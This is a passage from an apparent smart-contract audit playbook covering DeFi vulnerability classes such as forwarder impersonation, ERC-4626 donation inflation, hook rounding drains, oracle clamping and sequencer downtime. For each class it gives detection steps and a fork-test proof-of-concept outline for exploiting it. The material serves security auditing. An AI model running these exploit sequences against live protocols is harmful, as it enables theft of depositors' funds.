- **RUN-IT (PoC):** Fork test. Create `MaliciousLiquidityRemover` contract. `removeLiquidity(pool, ...)` on Curve ETH pool → in the receive() ETH fallback, call `lending.borrow(maxAmount)` where `lending.getCollateralValue()` calls `curve_pool.get_virtual_price()`. Assert `borrow()` succeeds with over-collateral value, resulting in bad debt. Cross-reference: CertiK Curve Conundrum writeup (https://www.certik.com/resources/blog/1oDd0j4Kx9dfym2vRwvf5Y-curve-conundrum-the-dforce-attack-via-a-read-only-reentrancy-vector-exploit).

---

### E10.3 — Trusted-forwarder / meta-transaction caller impersonation at contract seam

- **Finds:** Access control checks that verify the forwarding contract but not the embedded `from` address, allowing an attacker to forge a trusted Keeper/operator identity through the forwarder and manipulate privileged state (oracle prices, withdrawal gates, position management).
- **Where / trigger:** Protocols that use EIP-2771 meta-transactions (`MinimalForwarder`, OpenGSN, Biconomy) where the on-chain contract checks `isTrustedForwarder(msg.sender)` to switch from `msg.sender` to the appended `_msgSender()` value, but the forwarder's `execute()` function doesn't validate that the EIP-712 recovered signer matches the `from` field in the request struct. KiloEx April 2025 ($7.5M): forwarder checked but from-vs-signer mismatch allowed impersonating Keeper addresses to set arbitrary oracle prices cross-chain (Base + BSC + opBNB, $7.5M).
- **Edge angle:** Auditors check `onlyKeeper` or `onlyOwner` modifiers on target contracts. They don't trace the EIP-2771 path where the forwarder is the actual `msg.sender`. The bug lives in the forwarder, one hop removed. Low competition because reviewers audit the *target* contract's access control, not the forwarder's signature recovery.
- **Detection steps:**
  1. Grep for `isTrustedForwarder`, `_msgSender`, `EIP2771`, `MinimalForwarder`, OpenGSN imports.
  2. Read the forwarder's `execute()` function: does it call `ecrecover` on the EIP-712 hash of the full Request struct? Does it compare the recovered signer to `req.from`? A missing `require(signer == req.from)` is the bug.
  3. For every privileged function that gates on `_msgSender()` (the extracted `from`), check if an attacker can supply an arbitrary `from` through the forwarder.
  4. Check cross-chain deployments — the same forwarder bug often exists on all chains the protocol deployed to.
- **RUN-IT (PoC):** Fork test. Deploy local `MaliciousForwarder` that passes arbitrary `from` data appended to the calldata. Call `forwarder.execute({from: trustedKeeperAddress, ...})` with attacker-signed data but fake `from`. Assert that `oracle.setPrice(newPrice)` succeeds with trustedKeeper identity. Then open/close positions to extract profit. One-chain PoC proves the access-control bypass; $-impact from actual position drain.

---

### E10.4 — ERC-4626 donation-attack share-price inflation at seam with lending market

- **Finds:** An attacker donates tokens directly to an ERC-4626 vault (bypassing `deposit()`), inflating `totalAssets()` and thus `convertToAssets()` (share price), then borrows against the inflated collateral value in an integrated lending market or gets a liquidation advantage.
- **Where / trigger:** Protocols where (a) ERC-4626 vault's `totalAssets()` reads `token.balanceOf(address(this))` directly (not a tracked variable), (b) the vault share is accepted as collateral by a lending protocol, and (c) the lending protocol calls `vault.convertToAssets(shares)` to compute collateral value. First-depositor inflation is crowded; the *composability seam* variant (vault → lender) is under-hunted. ResupplyFi March 2026 ($9.8M, $4K flash loan); sDOLA Llamalend March 2026 ($240K); Mountain Protocol / wUSDM Venus 2024 ($716K bad debt).
- **Edge angle:** The inflation attack on a standalone vault is well-known (C1 territory). What's EDGE: the attack that CROSSES into the lending market via a live integration. Many audits check the vault in isolation, missing that the vault's share price is consumed trustingly by a lending market's collateral pricing function.
- **Detection steps:**
  1. Find `convertToAssets()` or `previewRedeem()` calls inside lending collateral valuation functions.
  2. Check vault's `totalAssets()` — does it use `token.balanceOf(address(this))` (manipulable) or a storage variable (safe)?
  3. Check if the lending market has a freshness check / TWAP of vault share price, or trusts the real-time `convertToAssets()` call.
  4. Compute: how many tokens to donate to meaningfully inflate share price vs borrow amount achievable? If `donation < gain`, it's exploitable.
  5. Check if any `virtual offset` (`_decimalsOffset() > 0`) or `totalAssets += 1` virtual deposit is in place — OZ's mitigation; absent = unprotected.
- **RUN-IT (PoC):** Fork. `deal(token, attacker, donationAmount)`. Call `token.transfer(vaultAddress, donationAmount)` directly (not via `deposit()`). Read `vault.convertToAssets(1 share)` — should be elevated. Call `lender.borrow(maxLTV * elevatedValue)`. Assert `borrowed > donated`. References: ResupplyFi nabilech.com writeup (https://nabilech.com/resupplyfi-rekt-how-a-4k-flash-loan-led-to-a-9-8m-erc-4626-donation-attack/); OZ ERC-4626 exchange-rate-manipulation report (https://www.openzeppelin.com/news/erc-4626-tokens-in-defi-exchange-rate-manipulation-risks).

---

### E10.5 — Uniswap v4 hook / callback flow-gap (mid-swap state inconsistency)

- **Finds:** Custom hooks that read or modify pool state during a swap callback when the pool's internal invariant hasn't been updated yet, allowing a caller to extract from the transient state.
- **Where / trigger:** Uniswap v4 `beforeSwap` / `afterSwap` hooks that (a) read `pool.getLiquidity()`, `pool.slot0()`, or `balanceOf(pool)` from within the hook, (b) interact with another protocol (lending market, vault) using that transiently stale value, or (c) modify the pool's internal accounting in a way that the post-swap liquidity delta check doesn't recapture. Bunni September 2025 ($8.4M): custom LDF (Liquidity Distribution Function) hook recalculated idle balance with rounding-UP instead of DOWN during `BunniHubLogic::withdraw()`, allowing 44 sequential small withdrawals to drain balances while burning minimal shares.
- **Edge angle:** V4 hooks are new (2024-2025 mainnet). Auditors check hooks as standalone code but don't model the multi-hop callback execution ordering where two hooks on two pools interact mid-swap. This is the lowest-competition edge in the entire V4 surface because only protocols with custom LDF/math hooks are affected.
- **Detection steps:**
  1. Find all `IHooks` implementations in scope. Read `beforeSwap`, `afterSwap`, `beforeAddLiquidity`, `afterRemoveLiquidity`.
  2. For each hook, check if it reads pool state that the swap hasn't finalized yet (pool reserve delta still pending commitment).
  3. Check rounding direction in any hook that computes token deltas — should always round AGAINST the user (i.e., round down for amounts out, round up for amounts required in).
  4. Check if the hook can be called multiple times in one transaction (44 calls × small rounding error = large drain — Bunni pattern).
  5. Model: does a loop of small operations accumulate rounding in attacker's favor faster than it drains LP shares?
- **RUN-IT (PoC):** Fork on a Uniswap v4 deployment. Write `AttackHook` caller that loops N times calling `hub.withdraw(smallAmount)`. After N iterations, assert `extracted > shares_burned * fair_price`. Start with N=10 and scale. Reference: Verichains Bunni analysis (https://blog.verichains.io/p/bunnixyz-vulnerability-exposed-how); Resonance Security blog (https://www.resonance.security/blog-posts/bunni-dex-hack-when-custom-liquidity-logic-pays-out-fantasy-money).

---

### E10.6 — Euler-style donateToReserves / missing checkLiquidity at seam of mint+donate+self-liquidate

- **Finds:** Protocols that allow a user to donate to reserves (burning collateral tokens without burning debt) create a synthetic insolvency that can be self-liquidated at a premium, with flash-loan capital amplifying the loop.
- **Where / trigger:** Lending protocols that implement a `donateToReserves()`, `burnProtocolTokens()`, or similar function that removes collateral-side accounting without reducing debt, combined with a dynamic liquidation bonus. Euler Finance March 2023 ($197M): `donateToReserves` burned eTokens but not dTokens; attacker looped mint-donate to create a violator account, then self-liquidated for the liquidation bonus, draining reserves. The core invariant violated: `eToken_balance >= dToken_balance` must hold for all accounts.
- **Edge angle:** This is a protocol-specific pattern but recurs in money-market forks that implement reserve donation as a "treasury" feature added post-audit (as Euler did). The bug lived in a function added AFTER the audit. Check changelog / commit history for functions added between last audit and current code.
- **Detection steps:**
  1. Grep for `donate`, `burnTo`, `reserve`, `protocol_fee` functions that reduce an account's asset-side tokens without reducing liability-side tokens.
  2. For each such function, check: does `checkLiquidity(msg.sender)` (or equivalent) execute AFTER the burn?
  3. Check if the liquidation function has a dynamic bonus (the larger the shortfall, the larger the bonus) — this amplifies the exploit.
  4. Check if debt can be used as collateral (`mintLeveraged`, `loop` function): if so, the flash-loan loop cost is much lower.
  5. Trace from the post-audit commit: what functions were added or modified AFTER the last audit? These are highest risk.
- **RUN-IT (PoC):** Fork. Flash loan `X` tokens. Call `mint(10X)` on the fork to get eTokens + dTokens. Call `donateToReserves(5X eTokens)` — should create shortfall if `checkLiquidity` is absent. Assert account is now liquidatable. Call `liquidate(violatorAccount)` from a second attacker-controlled address. Assert liquidation bonus > cost. Reference: Cyfrin Euler deep dive (https://www.cyfrin.io/blog/how-did-the-euler-finance-hack-happen-hack-analysis); Olympix invariant post (https://olympixai.medium.com/eulers-197m-collapse-shows-why-invariants-matter-more-than-audits-451da9026e12).

---

### E10.7 — Same-asset as both oracle source and collateral (circular pricing, self-referential oracle)

- **Finds:** A protocol that uses the price of token A to value collateral AND allows token A to be deposited as collateral creates circular pricing — an attacker who holds enough token A can move the oracle price, inflate collateral value, borrow more token A, move price further, repeat.
- **Where / trigger:** Protocols that list their own governance token (or LP token of their own pool) as collateral, and price it using the same pool they provide liquidity to. Pattern: `getCollateralValue(gov_token)` → reads `gov_token/ETH` Uniswap V2 pool price → attacker flash-borrows ETH, buys gov_token, collateral value rises, borrows more ETH, sells gov_token, repays. Ample Finance (2021, $31M), Mango Markets (2022, $114M) are canonical; the pattern STILL APPEARS in 2024-2025 for long-tail asset lending markets.
- **Edge angle:** The circular dependency is obvious when described, but auditors get used to seeing governance tokens as collateral (it's listed as "low risk" in many audit scope documents). The under-hunted variant: a SECONDARY market (e.g., a new chain's native DEX) is used as the oracle for a CROSS-CHAIN collateral on the same chain, where liquidity is thin enough to move.
- **Detection steps:**
  1. List all accepted collateral tokens. For each, trace the oracle path to the final price source.
  2. Check: does the final price source include a liquidity pool that the protocol itself (or its governance token) participates in as a major LP?
  3. Compute: what flash-loan capital is needed to move the oracle price 2x? Is that less than the maximum borrowable?
  4. Check if the protocol deploys on new chains with thin liquidity where the same oracle setup breaks.
- **RUN-IT (PoC):** Fork on a block where target pool has <$1M liquidity. Flash borrow to push price. Assert collateral value in lending market increases proportionally. Assert borrow limit allows extraction > flash loan cost.

---

### E10.8 — Cross-protocol reward token reentrancy at seam (Penpie / Convex pattern)

- **Finds:** Protocols that aggregate rewards from third-party protocols (e.g., Pendle, Convex, Aura) and distribute them via a callback / harvest function allow an attacker to re-enter the aggregator during the reward distribution callback if the reward token itself triggers a callback (ERC-777, callback on transfer, or the underlying protocol's reward distribution calls back into the aggregator).
- **Where / trigger:** Reward aggregators that call `harvest()` → external protocol distributes reward tokens → if reward token is ERC-777 or the distributor has a `tokensReceived` hook → attacker's contract re-enters `harvest()` or `claimRewards()` before balance is updated. Penpie September 2024 ($27M): Pendle's reward distribution called back into Penpie's reward contract before Penpie's internal balances were updated, allowing attacker to claim rewards multiple times within one transaction amplified by flash-borrowed Pendle LP tokens to inflate their share.
- **Edge angle:** Classic reentrancy is C1 territory. This specific pattern (cross-protocol reward → callback → re-enter aggregator) requires reading two protocols simultaneously and modeling the callback ordering. Most auditors check each protocol's reentrancy guard independently, missing that the guard is on the aggregator but the entry point is the external reward distributor.
- **Detection steps:**
  1. Find all `harvest()`, `claimRewards()`, `getReward()` functions that call into external protocols.
  2. Check if the external protocol's reward distribution can trigger a fallback/receive/tokensReceived on the caller.
  3. Check if the aggregator updates its accounting BEFORE or AFTER the external call.
  4. Check if an attacker can flash-borrow the LP token to inflate their share, claim inflated rewards, return LP.
- **RUN-IT (PoC):** Fork on Penpie or similar aggregator. Flash borrow large amount of Pendle LP. `MaliciousRewardToken.tokensReceived()` re-enters `aggregator.claimRewards()`. Assert multiple reward claims succeed without LP token balance decrement. Reference: Zealynx flash loan attack anatomy (https://www.zealynx.io/research/web3-attack-vectors/flash-loan-attacks).

---

### E10.9 — Unauthenticated swap / flash callback (`msg.sender != pool`)
- **Finds:** A pool/flash callback that does not verify the caller is the genuine pool/lender → attacker invokes the callback DIRECTLY with forged deltas, making the contract pay out / mint LP / settle as if a real swap happened.
- **Where / trigger:** `uniswapV3SwapCallback(int256,int256,bytes)` · `pancakeV3SwapCallback` · `algebraSwapCallback` · `onFlashLoan(...)` · `executeOperation(...)` · v4 `unlockCallback` — lacking `require(msg.sender == pool)` or a CREATE2 check `require(msg.sender == PoolAddress.computeAddress(factory, key))`. Routers, leverage vaults, LP zappers, hooks.
- **Edge angle:** top-frequency seam, ABSENT in v1. Reviewers assume the callback is only reachable via a real swap; it is a plain external function anyone can call. Slither does not flag missing pool-auth in callbacks. An `amount0Delta>0||amount1Delta>0`-only guard is bypassable (attacker supplies their own deltas).
- **Detection steps:** grep every callback selector; for each confirm a sender check against the canonical pool (factory+CREATE2 or a stored immutable set at init); trace whether the callback transfers tokens / credits state using attacker-controlled `bytes data`.
- **RUN-IT (PoC):** forge fork; attacker contract calls `target.uniswapV3SwapCallback(fakeDelta0, fakeDelta1, abi.encode(attackerParams))` directly; `assertGt(token.balanceOf(attacker), before)` with no real pool interaction.

### E10.10 — ERC-4337 paymaster / bundler economic seam
- **Finds:** A paymaster that sponsors gas without binding sponsorship to bounded execution → attacker drains the paymaster deposit (passes `validatePaymasterUserOp` but maximizes gas, or reverts `postOp` to escape payment) or griefs the bundler.
- **Where / trigger:** `validatePaymasterUserOp` returning a context `postOp` mishandles; no per-user/per-op spend cap; `postOp` revert path that lets the op avoid payment. EntryPoint v0.6/0.7.
- **Edge angle:** AA is new; paymaster economics under-audited; the seam spans paymaster ↔ EntryPoint ↔ bundler, invisible to single-contract review.
- **Detection steps:** read `validatePaymasterUserOp`/`postOp`; confirm sponsor spend is capped and `postOp` cannot be reverted to escape charge; check `validationData` time-bounds and the deposit-vs-maxCost accounting.
- **RUN-IT (PoC):** fork with EntryPoint; craft a userOp that passes validation, maximizes execution gas, and reverts in `postOp`'s first pass; `assertLt(paymaster.getDeposit(), before - attackerCost)`.

### E10.11 — Cross-domain (non-bridge) message-sender spoof
- **Finds:** A contract authorizing a privileged action relayed cross-domain but checking the messenger identity incompletely → attacker forges the authorized originator. Distinct from E13 bridges: this is config/governance relayed L1↔L2.
- **Where / trigger:** `require(msg.sender==l2Messenger && l2Messenger.xDomainMessageSender()==l1Owner)` with ONE leg missing; Arbitrum L1→L2 aliasing (`l1Addr + 0x1111...0000`) not applied; CCIP receivers not checking BOTH `sourceChainSelector` AND `sender`.
- **Edge angle:** reviewers audit bridges, not "an admin action arriving from the other domain." OP-stack / Arbitrum / CCIP / LayerZero-OApp config paths.
- **Detection steps:** find every cross-domain-authorized fn; confirm it checks (a) the messenger contract, (b) the decoded original sender, (c) the source chain/domain. Any missing leg = spoofable.
- **RUN-IT (PoC):** fork L2; call the privileged fn through a mock messenger returning `xDomainMessageSender()=attacker`; assert it succeeds → unauthorized config/withdraw.

### E10.12 — LST / restaking dependency composition
- **Finds:** A protocol integrating an LST/LRT or restaking position that trusts its exchange-rate / withdrawal-queue / slashing behavior → a slash or queued (non-instant) withdrawal desyncs accounting, enabling over-borrow or stuck funds.
- **Where / trigger:** collateral valued via `stETH.getPooledEthByShares` / an LRT rate-provider; withdrawal assumed atomic; slashing not modeled. EigenLayer AVS integrations.
- **Edge angle:** restaking is the 2024–25 frontier; the seam is protocol ↔ LST/AVS; few model slashing socialization downstream (cross-link E5.13, E11).
- **Detection steps:** trace the LST/LRT rate into collateral math; model a negative rebase / slash and a queued withdrawal; verify liquidation + accounting still hold.
- **RUN-IT (PoC):** fork; force a stETH negative rebase via `vm.store` on Lido `totalShares`/`totalPooledEther`; assert a previously-healthy position is now insolvent yet un-liquidatable (or borrow exceeds real backing).

### E10.13 — Router / periphery residual-funds + standing-approval sweep
- **Finds:** Tokens (refunds, over-transfers, dust) left in a router/periphery between calls, or standing approvals, are claimable by the next caller → attacker sandwiches a victim's flow to steal the residual.
- **Where / trigger:** routers holding funds mid-multicall; public `refundETH`/`sweepToken`/`unwrapWETH9`; leftover `approve(spender, max)`.
- **Edge angle:** periphery is assumed stateless; residual balances + standing approvals are the real seam.
- **Detection steps:** after each user flow, check the contract's token balance and outstanding approvals; can a third party claim them in a following tx / same block?
- **RUN-IT (PoC):** fork; victim's swap leaves residual; attacker calls `sweepToken`/re-enters and takes it; `assertGt(attacker.bal, before)` sourced from victim's residual.

### E10.14 — Intent / solver settlement seam
- **Finds:** Intent protocol where solver-supplied calldata/route isn't fully constrained by the signed intent → solver settles against a worse-than-signed price or keeps surplus that should accrue to the user.
- **Where / trigger:** `settle(order, solverCalldata)` where the solver controls routing; signed order missing a binding on actual-fill vs min-out; surplus not returned. CoW/UniswapX/1inch-Fusion/Across.
- **Edge angle:** intents are 2024–25 frontier; the seam is user-intent ↔ solver-freedom; reviewers check the signature, not what the solver can still choose.
- **Detection steps:** diff exactly what the signature commits vs what the solver controls at settlement; can the solver satisfy the signature while underpaying the user or keeping surplus?
- **RUN-IT (PoC):** fork (pin a recent block); read the current on-chain mid-market price for the token pair to compute `fairOut = inputAmount * midPrice * (1 - poolFee)`; sign an intent with `signedMinOut = fairOut * 0.99` (1% slippage tolerance); as the solver, settle via a worse-than-mid route returning exactly `signedMinOut` to the user; assert `userReceived == signedMinOut`, `userReceived < fairOut`, and `solverBalanceDelta == fairOut - signedMinOut > 0` (solver keeps the surplus that should have gone to the user).

### E10.15 — Hook-to-hook composition (v4 multi-hook interaction)
- **Finds:** A Uniswap-v4 hook on pool A that calls into pool B (whose own hook fires) mid-swap → the two hooks observe each other's transient, not-yet-settled state, enabling extraction the single-hook review misses. (Promoted from v1's conditional note.)
- **Where / trigger:** protocols deploying multiple interacting hooks, or a hook that routes through another hooked pool inside `beforeSwap`/`afterSwap`; shared transient storage (`tstore`) across hooks.
- **Edge angle:** v4 multi-hook composition is brand-new; auditors review each hook in isolation; the cross-hook callback ordering is the seam.
- **Detection steps:** map every hook that calls a pool which itself has a hook; check what transient/flash-accounting state each reads before the PoolManager settles; can hook B act on hook A's pending delta?
- **RUN-IT (PoC):** fork on a v4 deployment with ≥2 interacting hooks; record `lpValueBefore = poolA.LPvalue() + poolB.LPvalue()` and `attackerBefore = token.balanceOf(attacker)`; drive a swap through pool A whose hook calls into pool B (which fires its own hook) mid-swap before `PoolManager.settle()`; after settlement, assert `token.balanceOf(attacker) > attackerBefore` (attacker gained) AND `poolA.LPvalue() + poolB.LPvalue() < lpValueBefore - (token.balanceOf(attacker) - attackerBefore)` (LP loss ≥ attacker gain); log the dollar extraction.

---

# E11 — Adversarial external-dependency real behavior

> **⚠ FLOOR, not ceiling.** GENERATOR (run first): for EVERY external dependency (oracle, token, sequencer, L1, bridge, LST, keeper, relayer) enumerate its REAL adversarial emission set from its OWN docs + source + incident history — what it can actually return or do (0 / negative / stale / wide-confidence / paused / reverting / reordered / slashed / rotated). Then verify the in-scope contract handles each. **Reachability = "can the dependency realistically produce it," NOT "can the attacker forge it."** Treat "trusted" as the assumption to break. The children are exemplars; any unlisted dependency behavior is in scope.

> Core thesis: the audit must model what an external dependency ACTUALLY can emit, not what it's documented to emit under normal conditions. Oracle prices can be 0, negative, stale, or duplicated. Sequencers can halt. Tokens can blacklist mid-transaction. Bridges can have guardian sets rotated. EVERY "trusted" external surface has adversarial failure modes that are under-modeled.

---

### E11.1 — Chainlink price returning 0 or negative without revert (minAnswer floor bypass)

- **Finds:** Protocols that check `answer > 0` but don't check `answer >= minAnswer` are vulnerable to the Chainlink aggregator's circuit-breaker clamping: when the real market price drops below `minAnswer` (a hardcoded floor set at deploy time), Chainlink returns `minAnswer` instead of the real price. An attacker can borrow against over-valued collateral when real price is far below the oracle price.
- **Where / trigger:** Lending/collateral protocols on any chain using Chainlink price feeds. The `AggregatorV3Interface.latestRoundData()` returns `(roundId, answer, startedAt, updatedAt, answeredInRound)`. `answer` can technically be negative (int256). Protocols that cast directly to `uint256` without `require(answer > 0)` silently accept negative prices as enormous uint256 values. The LUNA crash (May 2022) triggered this with Venus Protocol's LUNA feed staying at `minAnswer` while real price approached zero — $13M bad debt.
- **Edge angle:** The `answer > 0` check is well-known. What's UNDER-HUNTED: (a) the `minAnswer` clamping on the way DOWN (not zero), meaning price is artificially high when asset crashes; (b) the `maxAnswer` clamping on the way UP (protocol pays too little for collateral liquidation). Most audits only check for zero/negative, missing the far more dangerous min/maxAnswer cliff.
- **Detection steps:**
  1. Grep for `latestRoundData()` in the codebase.
  2. For each: does the code check `answer > 0`? Does it ALSO check `answer >= feed.minAnswer()` and `answer <= feed.maxAnswer()`? (Access these via the aggregator's underlying contract, not the proxy.)
  3. Lookup the actual Chainlink aggregator deployment for each feed and read `minAnswer` / `maxAnswer` — for ETH/USD it's typically $1 / $100,000. Check if collateral assets have unusual min floors.
  4. Simulate: if the real market price is 10% of minAnswer, what's the LTV exposure from stale oracle data?
- **RUN-IT (PoC):** Fork. Deploy a `MockChainlinkFeed` that returns `minAnswer` (e.g., 1e8 for $1 LUNA floor). Set as oracle. Call `lend.borrow(maxAmount)`. Assert borrow succeeds at artificially high collateral value. Assert protocol is undercollateralized relative to real price. Reference: Cyfrin Chainlink oracle attacks (https://medium.com/cyfrin/chainlink-oracle-defi-attacks-93b6cb6541bf).

---

### E11.2 — L2 sequencer downtime: Chainlink stale price + forced liquidation window

- **Finds:** L2 protocols using Chainlink price feeds without checking the sequencer uptime feed allow two attack patterns: (a) borrowing against stale (still-high) prices after asset crashes during downtime; (b) blocking legitimate liquidations of underwater positions by waiting for the sequencer to come back up.
- **Where / trigger:** Any DeFi protocol deployed on Arbitrum, Optimism, Base, zkSync, Starknet that consumes Chainlink data feeds WITHOUT calling the `ArbitrumSequencerUptimeFeed` (or equivalent). During sequencer downtime, Chainlink L2 feeds stop updating because the L2 OCR network can't post. The feed's `updatedAt` timestamp drifts past the staleness threshold, but many protocols don't check staleness. BendDAO 2024 Code4rena finding: missing sequencer check on Arbitrum (`2024-07-benddao-findings` issue #24). Debita 2024: issue #682. Iron Bank 2023: issue #282.
- **Edge angle:** The sequencer uptime check is documented in Chainlink docs but routinely absent in new deployments. Competition varies: Code4rena / Sherlock have marked this Medium-HIGH depending on contest. ON IMMUNEFI it's higher payout than on contests because Immunefi pays on actual exploitability, not theoretical. Key: the attack requires sequencer to actually go down — it HAS happened (Arbitrum 2022, Optimism 2022). Document the historical downtime events.
- **Detection steps:**
  1. Check chain of deployment (is it an L2?). If yes, grep for sequencer uptime check: `sequencerUptimeFeed`, `SEQUENCER_UPTIME_FEED`, `startedAt` time-since-downtime check.
  2. Read `latestRoundData()` call sites — do they include grace period check after sequencer comes back online?
  3. Check the staleness threshold: is it longer than the longest recorded sequencer downtime? (Arbitrum had ~9 hour outage in 2022.)
  4. Model: during the longest documented downtime, what collateral price drift is plausible? Is borrowing or avoiding liquidation profitable?
- **RUN-IT (PoC):** Fork Arbitrum at block just before a documented downtime. Simulate: (1) `vm.warp(block.timestamp + 3600 * 9)` (9 hour downtime). (2) Asset price (per Coingecko historical) dropped 20%. (3) Call `oracle.getPrice()` — assert it returns stale (pre-drop) value because no sequencer check. (4) Call `borrow(maxAmount)` with stale-priced collateral. Assert `borrowed > current fair value`. Reference: evmresearch.io security pattern (https://evmresearch.io/security-patterns/DeFi+protocols+on+L2+must+check+L2+sequencer+uptime+before+consuming+Chainlink+price+feeds+to+prevent+stale+data+exploitation); lopotras Medium (https://medium.com/@lopotras/l2-sequencer-and-stale-oracle-prices-bug-54a749417277).

---

### E11.3 — ERC-20 token blacklist / transfer revert mid-transaction breaking protocol state

- **Finds:** Protocols that transfer USDC, USDT, or other tokens with blacklist/pause functionality on behalf of users can be locked (DoS) or left in inconsistent state if the transfer reverts mid-operation after state has been updated (partial update).
- **Where / trigger:** Functions that (a) update protocol state (e.g., record debt, burn shares, close position), (b) then call `token.transfer(user, amount)` — if the user is blacklisted, the transfer reverts, but if the state update already wrote to storage, the protocol is in an inconsistent state. Also: protocols that batch multiple users' withdrawals in a single transaction where one blacklisted user causes the entire batch to revert. Also: USDC's `pause` (freezes ALL transfers) can make an entire protocol non-functional for the pause duration.
- **Edge angle:** Auditors check "non-standard tokens" but typically in the context of fee-on-transfer. The blacklist-as-griefing-weapon is under-modeled: an attacker can INTENTIONALLY get themselves blacklisted (or target a specific user) to cause a protocol's state machine to hang. The partial-update + revert combination is the seam bug — the state write and the token transfer are in different positions in the function, separated by other logic.
- **Detection steps:**
  1. List all tokens the protocol handles. For each, check: does it have `blacklist(address)` or `freeze` or `pause` functions? (USDC, USDT, WBTC, many stablecoins.)
  2. For each protocol function that transfers a blacklistable token: does the state update happen BEFORE or AFTER the transfer? If before: what is the state if the transfer reverts?
  3. Check batch operations — if a loop transfers to multiple users and one fails, does the whole batch revert? Is the state left consistent?
  4. Check if the protocol has a withdrawal queue or pull-payment pattern vs push-payment — pull is safe, push is risky.
- **RUN-IT (PoC):** Fork. Impersonate USDC `blacklister` role: `vm.prank(usdc.blacklister()); usdc.blacklist(attacker)`. Then call `protocol.withdraw(attacker, amount)`. Assert: if state was updated before transfer, state is now inconsistent (shares burned, tokens not received). Separately: assert griefing of a batch containing the blacklisted address blocks all other users. Reference: d-xo/weird-erc20 (https://github.com/d-xo/weird-erc20).

---

### E11.4 — Fee-on-transfer / rebasing token accounting desync (protocol assumes 1:1 transfer)

- **Finds:** Protocols that record `amount` as the deposited amount but receive `amount - fee` due to fee-on-transfer, creating a phantom balance that can be over-withdrawn, or that track a fixed share count for rebasing tokens that silently increase/decrease all balances.
- **Where / trigger:** Any `deposit(amount)` function that does `balances[user] += amount` then `token.transferFrom(user, address(this), amount)` — for fee-on-transfer tokens, the actual received is `amount * (1 - fee_rate)`. Over time, recorded balances exceed actual token holdings. On withdrawal, the last user to withdraw gets nothing. Rebasing variant: protocol holds 100 stETH, internal share-count says "100 shares = 100 stETH," but after positive rebase the vault now has 101 stETH — the 1 extra is untracked, claimable by an attacker who does a tiny deposit-then-withdraw to capture the rounding surplus.
- **Edge angle:** The "use balanceOf diff" pattern (check balance before and after transfer) is known but routinely omitted in 2025 codebases for "efficiency." The rebasing surplus capture is specifically under-hunted: auditors check that rebasing doesn't BREAK the accounting (share price goes up), but miss that the ROUNDING of the surplus accrual allows small extractions. Code4rena Renzo 2024 (issue #289): withdrawal of rebasing tokens caused revert or fund loss.
- **Detection steps:**
  1. List all supported tokens. For each: is it a fee-on-transfer token (PAXG, SAFEMOON-era tokens, some DeFi project tokens have this)? Is it rebasing (stETH, aTokens, cTokens)?
  2. For fee-on-transfer: does every `transferFrom` to the protocol use a balance-diff pattern? (`uint256 before = token.balanceOf(address(this)); token.transferFrom(...); uint256 after = token.balanceOf(address(this)); uint256 actual = after - before;`)
  3. For rebasing: does the protocol convert to shares on deposit and back to tokens on withdrawal using the current rebase rate? Or does it record raw token amounts?
  4. Check withdrawal: if total recorded balances > actual token balance, who bears the loss?
- **RUN-IT (PoC):** Fork using a real fee-on-transfer token (e.g., find one with 1% fee). `deposit(1000)`. Assert `recorded_balance[attacker] == 1000`. Assert `token.balanceOf(protocol) == 990` (after 1% fee). `withdraw(1000)` — assert revert or under-delivery. For rebasing: fork stETH. `deposit(100 stETH)`. Simulate rebase: `vm.store(stETH_address, shareSlot, newValue)`. `withdraw(100 stETH + surplus)` — assert extraction succeeds. Reference: 0xnolo Medium (https://medium.com/@0xnolo/fee-on-transfer-rebase-tokens-an-erc-20-security-bug-you-need-to-know-f4e5badea1ee); d-xo weird-erc20 (https://github.com/d-xo/weird-erc20).

---

### E11.5 — Pyth price confidence interval / exponent sign exploit

- **Finds:** Protocols using Pyth Network price feeds that don't validate the `expo` field (can be negative, making price = `price * 10^expo` — a large negative exponent means a tiny price multiplied by nearly-zero) or don't check the `conf` (confidence interval) field, allowing stale, uncertain, or near-zero prices to be accepted as valid collateral values.
- **Where / trigger:** Pyth's `PriceFeed.getPriceUnsafe()` or `getPrice()` returns a `Price` struct with fields `price: i64`, `conf: u64`, `expo: i32`, `publish_time: u64`. The `expo` is negative for most pairs (e.g., `-8` means divide by 10^8). A malformed or adversarial feed could return `expo = +2` making price 100× larger. The `conf` field (uncertainty spread) can be ±5% — for volatile assets during market stress, accepting prices outside 2×conf as valid allows stale/uncertain price acceptance. Radcipher Medium: 4 critical oracle bugs including Pyth-specific patterns.
- **Edge angle:** Most auditors check Chainlink staleness. Pyth's `conf` interval check is almost never implemented in production despite Pyth's own docs recommending `require(price.conf * 10 <= price.price)`. The expo sign is rarely validated. Low competition because Pyth is less common than Chainlink; auditors who specialize in one don't know the other.
- **Detection steps:**
  1. Grep for `IPyth`, `PythStructs`, `pyth`, `getPriceUnsafe`, `getPriceNoOlderThan`.
  2. For each price consumption: does it validate `expo` is within expected range (e.g., -18 to -1 for token prices)?
  3. Does it check `conf * confScale <= abs(price)`? (Pyth recommendation: reject if conf > 10% of price.)
  4. Does it check `publishTime` freshness (Pyth doesn't auto-reject stale prices — caller must check)?
  5. Is the `price` field cast to uint256 without checking it's positive (it's int64)?
- **RUN-IT (PoC):** Fork with a mock Pyth implementation. Return `price = 100, conf = 99, expo = -8` — this is an essentially meaningless price with 99% confidence interval. Assert protocol accepts it. Then borrow at the returned price. Assert profit relative to actual market price. For expo: return `expo = +2` (100× amplified price). Assert over-borrowing.

---

### E11.6 — Non-monotonic L2 block.timestamp / L1 reorg invalidating time-locked state

- **Finds:** Protocols with timelocks, vesting schedules, or TWAP windows that rely on `block.timestamp` being strictly monotonic are broken by L2 chains where the sequencer can re-order blocks (or where L1 reorgs cause L2 timestamps to jump backward during canonical chain reconciliation).
- **Where / trigger:** On Optimism and Arbitrum, `block.timestamp` is set by the sequencer and CAN be non-monotonic across reorgs. A timelock that stores `unlockTime = block.timestamp + 7 days` can have `unlockTime` become reachable immediately if the canonical chain reorg resets the timestamp. TWAP windows can be invalidated similarly. On Starknet and zkSync, `block.timestamp` semantics differ from Ethereum mainnet. Canonical example: if a bridge message is submitted during a reorg window, the timestamp of the submission can be different from the timestamp of the confirmed block.
- **Edge angle:** Auditors check `block.timestamp` manipulation resistance in the context of miners (EVM mainnet). L2-specific non-monotonicity from reorgs is almost never modeled. Competition is very thin — requires chain-specific knowledge.
- **Detection steps:**
  1. List all uses of `block.timestamp` for locking / scheduling / TWAP calculation.
  2. Check: does the protocol assume `block.timestamp` never decreases? (e.g., `require(block.timestamp > lastUpdate)` — will revert during backward jump but still break state.)
